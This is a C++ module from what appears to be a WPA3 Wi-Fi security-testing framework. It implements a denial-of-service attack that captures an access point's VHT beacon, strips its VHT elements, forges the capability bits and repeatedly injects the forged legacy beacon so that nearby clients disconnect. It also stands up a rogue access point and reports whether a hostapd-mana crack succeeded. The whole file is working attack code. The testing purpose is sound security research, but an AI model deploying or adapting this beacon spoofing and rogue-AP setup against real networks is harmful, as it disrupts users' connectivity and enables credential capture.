#include "attacks/DoS_soft/expected_vht_beacon/expected_vht_beacon.h"
#include <algorithm>
#include <chrono>
#include "net_parser/dot11/dot11_defs.h"
#include "net_parser/radiotap_defs.h"
#include "attacks/components/setup_connections.h"
#include "attacks/mc_mitm/MonitorSocket.h"
#include "ex_program/external_actors/ExternalConn.h"
#include "interrupt.h"
#include "logger/error_log.h"
#include "logger/log.h"
#include "logger/log_util.h"
#include "observer/dmesg_wrapper.h"
#include "observer/tshark_wrapper.h"
#include "scan/active/scan_AP.h"
#include "system/wifi_channel.h"
#include "visual/result_helper.h"
namespace wpa3_tester::expected_vht_beacon_attack {
using namespace std;
using namespace chrono;
// build a legacy-looking beacon from a real VHT beacon
// keeps only (SSID, rates, DS, TIM, RSN, op-classes)
// sets capabilities to ESS+ShortPreamble (0x0011)
// drops VHT_CAP / VHT_OP and everything else
// mac80211 then fires "AP appears to change mode (expected VHT, found legacy)"
// - disconnects (on 2_4GHz)
// - on 5GHz disconnect without similar log
frame_raw_t build_legacy_beacon(const frame_raw_t &src) {
	const uint16_t rt_len = radiotap::get_rt_len(src);
	const size_t fixed_start = rt_len + sizeof(dot11::MgmtHdr);
	if(src.size() < fixed_start + dot11::BEACON_FIXED) return {};
	// copy radiotap + MgmtHdr + beacon fixed fields verbatim
	const size_t ie_start = fixed_start + dot11::BEACON_FIXED;
	frame_raw_t dst(src.begin(), src.begin() + static_cast<ptrdiff_t>(ie_start));
	// overwrite capabilities (last 2 bytes of beacon fixed): ESS + ShortPreamble = 0x0011
	const size_t caps_off = fixed_start + sizeof(dot11::Timestamp) + sizeof(dot11::BeaconInterval);
	dst[caps_off]     = 0x11;
	dst[caps_off + 1] = 0x00;
	// copy only allowed IEs
	static constexpr array<dot11::IE, 6> allowed = {
		dot11::IE_SSID, dot11::IE_RATES, dot11::IE_DS_PARAM_SET, dot11::IE_TIM,
		dot11::IE_RSN, dot11::IE_SUPPORTED_OP_CLASSES,
	};
	const uint8_t *ies = src.data() + ie_start;
	const size_t ies_len = src.size() - ie_start;
	for(size_t i = 0; i + dot11::IE_HDR_SIZE <= ies_len;) {
		const uint8_t tag = ies[i], len = ies[i + 1];
		if(i + dot11::IE_HDR_SIZE + len > ies_len) break;
		if(ranges::find(allowed, static_cast<dot11::IE>(tag)) != allowed.end()) {
			dst.push_back(tag);
			dst.push_back(len);
			dst.insert(dst.end(), ies + i + dot11::IE_HDR_SIZE, ies + i + dot11::IE_HDR_SIZE + len);
		}
		i += dot11::IE_HDR_SIZE + len;
	}
	return dst;
}
static void inject_legacy_beacons(
	const MacAddr &ap_mac, const string &iface, const int attack_time_sec, const int ms_interval) {
	log(LogLevel::INFO, "Scanning for AP beacon on {}", iface);
	const frame_raw_t raw_beacon = scan::RSN_scan(iface, 20, ap_mac); //TODO hardcoded
	if(raw_beacon.empty()) throw run_err("expected_vht_beacon: AP beacon not found - check channel and AP MAC");
	log(LogLevel::INFO, "Beacon captured, stripping VHT IEs and injecting");
	const frame_raw_t legacy = build_legacy_beacon(raw_beacon);
	if(legacy.empty()) throw run_err("expected_vht_beacon: beacon parse failed");
	const MonitorSocket sender(iface, nullopt);
	const auto end = steady_clock::now() + seconds(attack_time_sec);
	while(steady_clock::now() < end) {
		sender.send(legacy, Channel{});
		interruptible_sleep(milliseconds(ms_interval));
	}
}
void setup_attack(RunStatus &rs) {
	components::client_ap_setup(rs, false);
	components::setup_rogue_ap(rs, nullopt);
}
void run_attack(RunStatus &rs) {
	const auto &att_cfg = rs.config().at("attack_config");
	const string iface = rs.get_actor("attacker").get(SK::iface);
	const MacAddr ap_mac = rs.get_actor("ap").get(SK::mac);
	const int attack_time = att_cfg.at("attack_time_sec");
	const int ms_interval = att_cfg.at("ms_interval");
	rs.start_observers();
	interruptible_sleep(seconds(att_cfg.at("sleep_before_sec")));
	if(g_interrupted) return;
	rs.process_manager.write_log_all(ATTACK_START_tag);
	inject_legacy_beacons(ap_mac, iface, attack_time, ms_interval);
	rs.process_manager.write_log_all(ATTACK_STOP_tag);
	interruptible_sleep(seconds(att_cfg.at("sleep_after_sec")));
	if(rs.get_actor("ap")->conn) rs.get_actor("ap")->conn->disconnect();
	rs.process_manager.stop_all();
}
void stats_attack(const RunStatus &rs) {
	vector<unique_ptr<GraphElements>> elements;
	rs.log_events(elements, { DISCONNECT, CONNECT, TESTER_TAGS });
	auto [rogue_ap_connected, crack_result] = visual::helper::hostapd_mana_crack(rs, elements);
	observer::tshark::pcap_events(rs, elements, { { "client", "wlan.fc.type_subtype == 0x08", "Beacon", "orange" } });
	observer::tshark::tshark_graph(rs, "client", elements);
	const auto window = visual::helper::get_run_window(rs);
	nlohmann::json result;
	result["client_disconnected"] = visual::helper::get_client_disconnected(rs, window);
	result["ap_disconnected"] = !get_time_logs(rs, "ap", "AP-STA-DISCONNECTED", window).empty();
	if(rogue_ap_connected) result["rogue_ap_connected"] = *rogue_ap_connected;
	if(crack_result) result["cracked"] = crack_result->cracked != 0;
	rs.save_result(result);
}
}
